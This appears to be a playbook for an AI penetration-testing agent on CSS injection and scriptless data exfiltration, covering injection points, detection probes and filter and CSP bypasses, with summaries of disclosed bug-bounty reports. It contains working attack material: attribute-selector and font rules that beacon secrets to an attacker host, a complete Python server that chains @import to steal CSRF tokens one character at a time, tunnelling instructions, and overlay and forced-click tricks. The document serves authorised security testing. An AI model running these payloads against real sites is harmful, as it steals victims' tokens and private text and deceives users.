---
name: css_injection
description: CSS injection and scriptless exfiltration — attribute-selector token theft, recursive @import chains, :has(), font unicode-range/ligature text leaks, lazy-load and scroll oracles, UI redress, sanitizer gaps, injection points (style attr, style tag, themes, markdown/BBcode, email, stylesheet path control)
---

# CSS Injection and Scriptless Exfiltration

If you can put CSS into a victim's page, you can (1) **read** attribute values
and, with more work, text from that page without any JavaScript, (2) **restyle**
it to hide, overlay or rewrite what the user sees, and (3) **beacon** from
mail clients that block remote images. Strict CSPs that block script do not
stop this. Impact is the data you extract or the action you induce, not "I can
change a colour".

Real when: the injected CSS can reach a page that contains a secret in an
attribute or text (CSRF token, API key, OAuth `state`/`code`, invite link,
reset token, message text), or you can turn it into a clickjacking/phishing
overlay on a sensitive screen, or you bypass a remote-content blocker.
Noise when the injection lands only in your own view (self-CSS), or the page
holds nothing sensitive, or CSP (`style-src`, `img-src`, `font-src`) blocks
every channel (check before writing it up).

## Attack surface

Where CSS gets in:

- **Inline `style="…"` attributes** built from user data (colour/size pickers, "custom theme" JSON, BBcode `[color=]`/`[size=]` tags, rich-text editors). Gives declarations only: no selectors and no `@import`, so mostly restyle/overlay and tracking beacons.
- **`<style>` blocks** with user input: `bgcolor`, `theme`, `color`, `font` GET params; `logo_url` concatenated into a stylesheet; markdown or chat parsers that allow raw `<style>`; HTML email bodies; page builders and "custom CSS" fields (the legit feature is the bug if the CSS applies to other users).
- **Break-out of a declaration**: value lands in `body{background:<HERE>}` → `}*{background:red` or `;}html{display:none;}` ends the rule and lets you write new rules (Slack custom theme #679969, Chaturbate `bgcolor` #386334).
- **Unquoted/unescaped `url(<HERE>)`**: `)` closes it and extra properties follow (Nextcloud/Roundcube `<body background=…>` #3590583).
- **Stylesheet path/URL control**: `theme.<param>.css` built from a query parameter (client-side path traversal to another file, or an **open redirect** on the same origin to an attacker-served stylesheet; CSS requests follow cross-origin redirects: Acronis #1245165).
- **Uploads served as CSS** (`text/css`, or any same-origin file loaded by a `<link>` injection; in quirks mode the MIME check is skipped).
- **HTML emails and notification templates** rendered in webmail/clients: `<style>`, `style=`, `<link>`, `background=` attribute.
- **Sanitizer allowlists** that keep `<style>`/`style=`/`<link rel=stylesheet>` (DOMPurify with `FORCE_BODY`, `ADD_TAGS:['style']`, SVG `<style>`, mXSS, BBcode/markdown libraries).
- **Server-rendered pages the victim loads later**: stored CSS in a chat/comment/issue/profile applies to any viewer = persistent victim-side injection (Rocket.Chat `marked` #1401268).

What is worth reading (sink must be in the same document the CSS applies to):
`<input type=hidden name=csrf value=…>`, `<meta name=csrf-token content=…>`,
`<a href="…token…">`, `data-*` attributes, `<input value>` of password/OTP/API-key
fields prefilled by the server, `<form action>` URLs with tokens, `<script
nonce=…>` (CSP nonce) and `<link nonce>` attributes (the nonce is an attribute
on the element, so it can be selected).

## Detection

| Probe (inject) | Signal |
|---|---|
| `}*{background:red` / `;}*{background:red;}` / `"><style>*{background:red}</style>` | page turns red → CSS injection, and tells you the break-out shape (value context, tag context, attribute context) |
| `<style>@import url(https://OAST/imp);</style>` (or `;}@import…` in a declaration break-out) | interactsh hit proves `@import` works from this sink and that `style-src` allows your host |
| `<style>*{background:url(https://OAST/bg)}</style>` | hit proves `img-src` allows beacons (needed for the exfil path) |
| `<style>@font-face{font-family:x;src:url(https://OAST/f)}*{font-family:x}</style>` | hit proves `font-src` channel (needed for text exfil) |
| `<link rel=stylesheet href=https://OAST/x.css>` | `<link>` allowed in sink |
| Value that includes `}`, `;`, `)` , `\`, `/*`, `@` | learn which characters are filtered; CSS escapes (`\75rl(`, `\40 import`) get past naive `url(`/`@import` blacklists |
| Target selector test: `input[type=hidden][name=csrf][value^=a]{background:url(https://OAST/a)}` against a page where you know the token's first letter | proves selectors match the real element |

Check the response CSP first: `style-src`, `img-src`, `font-src`, `default-src`,
`connect-src` do not matter for CSS, but `style-src` (no `'unsafe-inline'`
and no attacker host) kills inline injection and `@import`, and `img-src`/
`font-src`/`default-src` decide which exfil channels exist. See `csp_bypass`.

Real vs false positive:

- **Is the CSS applied to a victim-visible page that holds a secret?** If the
  injection is only in your own session's settings page, say so: self-CSS.
- **Is the secret reachable by selectors?** A token in JS memory or in a
  cookie is not. It must be an attribute value (or text, for the font method).
- **Can the exfil channel fire?** A hit on your listener from the CSS in the
  victim browser is the proof, not the page turning red.

## Exploitation and escalation

### 1. Attribute-selector exfiltration (the workhorse)

One rule per candidate character; the browser requests the URL of the rule that
matches. Discover the value left to right:

```css
input[name=csrf][value^="a"]{background:url(//ATT/l?p=a)}
input[name=csrf][value^="b"]{background:url(//ATT/l?p=b)}
/* … for the whole alphabet; then the 2nd char given the 1st, etc. */
```

Operators: `^=` prefix, `$=` suffix (read from the end too), `*=` contains,
`~=` word, `|=` dash prefix; add ` i` for case-insensitive. Reading prefix **and**
suffix in parallel halves the rounds and lets you stitch the middle with `*=`.

**Hidden inputs do not render, so `background` on them never loads.** Work
around it:

- Target a visible sibling: `input[name=csrf][value^="a"] + label{background:url(…)}`, or `~ *`.
- Use `:has()` on a rendered ancestor: `form:has(input[name=csrf][value^="a"]){background:url(…)}`.
- For `<meta name=csrf-token content=…>` and other `<head>` data, make them render: `head,meta,style{display:block}` then `meta[name=csrf-token][content^="a"]{background:url(…)}`.
- Or use properties that fetch regardless of paint: `list-style-image`, `content:url()`, `cursor:url()`, `border-image-source`, `mask-image`, `@font-face` + `font-family`.

### 2. Getting more than one character: recursive `@import` chain (single injection)

The injection is just `@import url(//ATT/s/0);`. Each served stylesheet
imports the next one (the server **blocks** until the previous leak arrives),
and carries the rules for the next character. The tool below runs the server
(stdlib, no installs). Start it, then inject `@import url(HOST/s/0);`:

```python
# /workspace/pocs/cssx.py   usage: python3 cssx.py http://127.0.0.1:8088 'input[name=csrf]' value
import sys, threading, string
from http.server import ThreadingHTTPServer, BaseHTTPRequestHandler
from urllib.parse import urlparse, parse_qs
HOST, SEL = sys.argv[1], sys.argv[2]; ATTR = sys.argv[3] if len(sys.argv) > 3 else 'value'
ALPHA = string.ascii_letters + string.digits + '-_'
known, cv = '', threading.Condition()
class H(BaseHTTPRequestHandler):
    def log_message(self, *a): pass
    def do_GET(self):
        global known
        u = urlparse(self.path); q = parse_qs(u.query)
        if u.path == '/l':                                   # leak callback
            with cv:
                p = q['p'][0]
                if len(p) > len(known): known = p; print('known:', known, flush=True); cv.notify_all()
            self.send_response(204); self.end_headers(); return
        if u.path.startswith('/s/'):                         # step n waits for n known chars
            n = int(u.path[3:])
            with cv: cv.wait_for(lambda: len(known) >= n, timeout=60)
            css = f'@import url({HOST}/s/{n+1});\n' + ''.join(
              f'{SEL}[{ATTR}^="{known}{c}"]{{background:url({HOST}/l?p={known}{c})}}\n' for c in ALPHA)
            self.send_response(200); self.send_header('Content-Type', 'text/css'); self.end_headers()
            self.wfile.write(css.encode()); return
        self.send_response(404); self.end_headers()
ThreadingHTTPServer(('0.0.0.0', 8088), H).serve_forever()
```

(Run it instead of the plain `http.server` on 8088. Use the visible-sibling or
`:has()` form from section 1 for hidden inputs by changing the rule template.)
Chrome applies a sheet's own rules while its `@import` is still pending, which
is what makes the chain work. Firefox handles this differently: test it, and
if the chain stalls use method 3.

Typical rate: a 32-char hex token in well under a minute in the agent's browser.
The victim page must stay open and the browser must not cache the sheets (the
server's changing responses are keyed per step; add `?r=<random>` to the first
import if you re-run).

### 3. No-chain variants (when `@import` is blocked or one-shot)

- **Iframe reload loop**: attacker page frames the vulnerable URL (`?color=}…`
  with the rules for step N) in a loop and rewrites the injection each time. Needs
  the target to be frameable (`X-Frame-Options`/`frame-ancestors`; use
  `window.open` if COOP does not block).
- **n-gram dictionary**: emit all **prefix, suffix and bigram/trigram** rules at
  once (`[value*="ab"]`…). Collected n-grams are stitched into the token; good for
  short fixed-alphabet tokens, ambiguous for repeats. Firefox needs no server
  hold; Chrome still fires for all matches.
- **Lazy-load / layout oracle** (no `url()` in the injected CSS needed): the
  page contains `<img loading=lazy src=//ATT/x-N>` far below; a matched rule
  changes layout (`margin-top:100vh`) so the image enters the viewport and is
  fetched. Works when `img-src` exists but CSS `url()` is filtered, but needs a
  second HTML injection or such an image already on the page.
- **`:target`, `:checked`, `:valid`, `:placeholder-shown`, `:focus`** pseudo-classes
  as oracles for page state, form validity, and typed values (typed
  `input.value` is a property, not an attribute, so `[value^=]` sees only what the
  server or a framework wrote to the attribute; React/Vue controlled inputs
  often do).

### 4. Text exfiltration with fonts (no attributes needed)

`unicode-range` makes the browser download a font **only if the element
contains a character in the range**:

```css
@font-face{font-family:x;src:url(//ATT/c?c=a);unicode-range:U+0061}
@font-face{font-family:x;src:url(//ATT/c?c=b);unicode-range:U+0062}
/* …one per character… */
.secret{font-family:x}
```

This gives the **set** of characters in the element, not order. Add order by
combining with ligatures (a font whose bigram ligatures differ in width) plus
`::-webkit-scrollbar`/container width oracles (Bentkowski's SVG-font technique),
or by narrowing: render the element in a tiny container with `overflow` so a
scrollbar-background rule fires only when the text is wider than N. Use this to
read message text, emails, names, short secrets where no attribute carries
them. High effort: first prove the cheap attribute path, use fonts for text.

### 5. Beyond exfiltration: impact without data

- **UI redress / phishing overlay**: `position:fixed;inset:0;z-index:9e9` with `content:` text or a `<form>`-lookalike over a sensitive page; relabel buttons with `::after{content:"…"}`; hide warnings. phpBB BBcode `[color]` → inline `position:fixed` skull overlay (#587727).
- **Forced clicks**: make a destructive button cover the viewport with `opacity:0` so any click triggers it; or restyle a link into a transparent full-page link.
- **Rewrite another user's messages**: `[data-username="alice"] p{font-size:0}[data-username="alice"] p::after{content:"…";font-size:initial}` impersonates inside chat (Rocket.Chat #1401268, #1379645).
- **Denial of use**: `html{display:none}` in a persistent theme survived reinstall in Slack's Mac app (#679969).
- **Email open tracking / remote image block bypass**: `background:url(//ATT/uid)` in inline CSS bypasses "block remote images" when the sanitizer rewrites `<img>` and `<style>` but not inline `background=` (Roundcube/Nextcloud #3590583, impact: deliverability tracking, IP disclosure).
- **Escalation**: stored CSS on admin-viewed pages + attribute-selector exfil of the admin CSRF token/API key → forged admin request (see `csrf`, `account_takeover`). Pair with a token-bearing `<form>` or `data-method` link (see `dangling_markup`).

## Bypasses

- **Filters on `url(`, `@import`, `expression(`, `javascript:`**: CSS hex escapes (`\75 rl(`, `@\69mport`), comments inside tokens do **not** work in `url(` but whitespace/escapes do; `image-set("//ATT/x" 1x)`, `-webkit-image-set(...)`, `src(...)`, `cross-fade`, `element()`, `@font-face`, `@namespace url()`; `image: u\72l(...)`.
- **`img-src` locked but analytics host allowed**: send via the allowed host the way dangling markup does (see `dangling_markup`: `www.google-analytics.com/collect?...&ea=`) if you control the receiving account.
- **`style-src` restricts hosts**: find an allowed host you control (user content on an allowed CDN, uploads, JSONP/reflection that returns CSS; see `csp_bypass`), or an open redirect on an allowed origin (CSS follows redirects).
- **`style-src 'nonce-…'` and no unsafe-inline**: inline `<style>` is dead; remaining routes are a same-origin file or reflection that serves CSS, `<link>`/`@import` to allowed hosts, and DOM-clobbered or injected elements that inherit the nonce (see `csp_bypass`).
- **Sanitizer keeps `style=` but strips `<style>`**: you only have declarations. Use `background:url()` beacon, `position:fixed` overlay, `--vars`, or `@container`-free tricks; selectors are not available. Look for a second, different sink.
- **Sanitizer drops `@import` inside `<style>` but keeps `<link rel=stylesheet>`**, or the reverse; test each.
- **Chrome `:has()` and Firefox differences**: `:has()` is in Chrome, Safari and Firefox 121+; if absent use sibling combinators (`+`, `~`).
- **Cache and rate**: add random query params to each stylesheet URL so the browser refetches. Chrome allows ~6 connections per host; the blocking `@import` chain uses one, so keep callbacks on another hostname if it stalls.
- **Case**: `value` attribute values are case-sensitive; `type=` and many enumerated attributes are not. Add `i` for case-insensitive matching of base64/hex.
- **Newer CSS** (`if()`, typed `attr()`, `@container style()`, scroll-driven animations) keeps shrinking the payloads needed; test them against the target's browser versions when classic selectors are blocked.

## Tooling in Baz's sandbox

- **Attacker server**: `python3 /workspace/pocs/cssx.py http://127.0.0.1:8088 'input[name=csrf]' value` (the recursive-import server above; edit the rule template for `:has()` or sibling selectors). Output prints `known: <prefix>` as characters arrive.
- **Victim browser = the Playwright browser tool** (`browser_navigate` to the page holding the secret with your injection; stay on the page for the chain). `127.0.0.1:8088` is reachable from it. Log in as the victim account first, then load the page carrying the injected stylesheet. Compare the extracted token against the real value from `browser_evaluate` (`document.querySelector(...).value`) to prove correctness.
- **Target must fetch/render the CSS in another user's browser** (stored injection viewed later) or cannot reach your localhost: `cloudflared tunnel --url http://localhost:8088` and use the https URL as `HOST`.
- **OOB for simple proof**: `interactsh-client` and `url(https://<id>.oast.fun/x)` for one-shot beacon tests (no chain) and email-open tests.
- **CSP and header checks**: `curl -sI URL | grep -i content-security-policy` or `repeat_request`; check `style-src`/`img-src`/`font-src` before investing time.
- **Browser versions**: run the PoC in default Chromium; say which Chrome/Firefox version it worked in.

## Proof standard

- Show the **injection point and payload** (URL or stored field), the **CSP**, and a **listener log** with the recovered secret from the victim account's page, equal to the real value (show both).
- Show the full flow once in a clean browser profile, victim logged in, no devtools flags.
- Then use the secret: CSRF token → forged state-changing request on the victim, API key → authenticated call. For pure restyle, a screenshot of the overlay over a sensitive action plus the exact victim steps.
- For email: the raw email, the client, the setting ("block remote images" on), and the callback.

## Triage reality

- Programs treat CSS injection as **low to medium** unless you leak a sensitive token or chain to account takeover; "I changed the background" and self-CSS are closed informative/N/A. A working token exfil (CSRF/API key/code) is accepted at high where the token authorises real actions.
- Stored CSS visible to other users (chat, comments, shared pages) that overlays UI or rewrites others' messages is a content-spoofing finding (low-medium), higher with a real phishing flow.
- Say honestly which CSP directives block the exfil; do not claim token theft under a locked-down `img-src`+`font-src` without a channel.
- Remote-content blockers (email) are low; severity depends on whether the tracking identifies users or leaks IP/location.

## Tells from disclosed reports

- **Break-out of an inline stylesheet value leaks the CSRF token (Chaturbate, #386334).** `/embed/admin/?bgcolor=}*{background:red` ended `body{background:…}` and let attribute selectors rebuild the token one character at a time; the report also noted POST responses with `text/html` as a path to XSS. High severity; the researcher supplied a hosted token-stealing PoC page.
- **Theme field is a CSS sink (Slack desktop, #679969).** Custom sidebar colour `#FFFFFF;} html {display:none;}` bricked the client persistently, and sharing the theme was the delivery. Researcher proposed message exfil by CSS keylogging but had no PoC; closed medium/no bounty.
- **BBCode to inline `style` (phpBB, #587727).** An unfiltered tag turned into a `style` attribute with quotes stripped: could not escape the attribute but `position:fixed` redressing the whole page was enough for a medium.
- **Stored CSS in the logo field (Coinbase, #315865).** `logo_url` unescaped inside a `<style>` tag; CSP blocked XSS but not CSS injection. Accepted as a finding, no bounty.
- **Chat markdown allows `<style>` (Rocket.Chat `marked`, #1401268).** `[data-username="x"] div div p{font-size:0}` + `::after{content:…}` rewrites a chosen user's messages and a fixed overlay blocks channel settings; persistent, triggers on view.
- **CSS file path from a query parameter plus an open redirect (Acronis, #1245165).** `?color_scheme=/../../PARAM` built `theme.PARAM.css`; the same-origin open redirect sent the stylesheet request to the attacker, giving full CSS injection and personal-data exfiltration. Look for any `*.css` built from a parameter.
- **Unquoted `url()` in an email body attribute (Roundcube via Nextcloud, #3590583).** `<body background="data:image/png,x);background:url(//ATT/track?uid=…">` closed the `url()` early and added a `background` property that skipped the remote-image blocker, so the email-open beacon fired with "Block remote images" on.
- **Stored CSS plus script gadgets chain to a forged POST (GitLab Jira issue title, #1533976).** HTML/CSS injection that survived DOMPurify combined with a script gadget to send an arbitrary POST as the viewer; the lesson is to treat any sanitizer-surviving markup as a stepping stone to gadgets, not an endpoint.
